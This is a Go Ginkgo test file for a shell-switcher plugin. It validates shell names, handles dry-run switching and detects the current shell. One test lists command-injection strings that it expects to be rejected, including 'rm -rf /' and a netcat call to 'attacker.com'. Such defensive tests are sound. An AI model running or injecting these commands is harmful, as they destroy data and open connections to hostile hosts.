package main_test

import (
	"context"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
	main "github.com/jameswlane/devex/packages/tool-shell"
)

var _ = Describe("Shell Switcher", func() {
	var plugin *main.ShellPlugin

	BeforeEach(func() {
		plugin = main.NewShellPlugin()
	})

	Describe("ValidateShell", func() {
		Context("with valid shells", func() {
			It("should accept bash", func() {
				Expect(plugin.ValidateShell("bash")).To(Succeed())
			})

			It("should accept zsh", func() {
				Expect(plugin.ValidateShell("zsh")).To(Succeed())
			})

			It("should accept fish", func() {
				Expect(plugin.ValidateShell("fish")).To(Succeed())
			})
		})

		Context("with invalid shells", func() {
			It("should reject powershell", func() {
				err := plugin.ValidateShell("powershell")
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("invalid shell"))
				Expect(err.Error()).To(ContainSubstring("powershell"))
			})

			It("should reject cmd", func() {
				err := plugin.ValidateShell("cmd")
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("invalid shell"))
			})

			It("should reject empty shell name", func() {
				err := plugin.ValidateShell("")
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("invalid shell"))
			})
		})

		Context("with dangerous input", func() {
			It("should reject shell names with special characters", func() {
				dangerousShells := []string{
					"bash; rm -rf /",
					"zsh && curl malicious.com",
					"fish | nc attacker.com 4444",
					"bash`whoami`",
					"zsh$(rm -rf /home)",
				}

				for _, shell := range dangerousShells {
					err := plugin.ValidateShell(shell)
					Expect(err).To(HaveOccurred())
					Expect(err.Error()).To(ContainSubstring("invalid shell"))
				}
			})
		})
	})

	Describe("handleSwitch", func() {
		Context("when switching shells", func() {
			It("should require target shell", func() {
				req := sdktest.NewRequest("switch").Build()
				_, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("target shell"))
			})

			It("honors dry_run for a valid shell", func() {
				req := sdktest.NewRequest("switch").
					Settings(map[string]any{"shell": "zsh"}).
					DryRun(true).
					Build()
				resp, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).NotTo(HaveOccurred())
				Expect(resp.Results).To(HaveLen(1))
				Expect(resp.Results[0].Status).To(Equal(sdk.StatusPlanned))
			})
		})
	})

	Describe("Shell Detection", func() {
		Context("DetectCurrentShell", func() {
			It("should detect shell from environment", func() {
				shell := plugin.DetectCurrentShell()
				Expect(shell).To(MatchRegexp("^(bash|zsh|fish|unknown|sh)$"))
			})
		})
	})
})
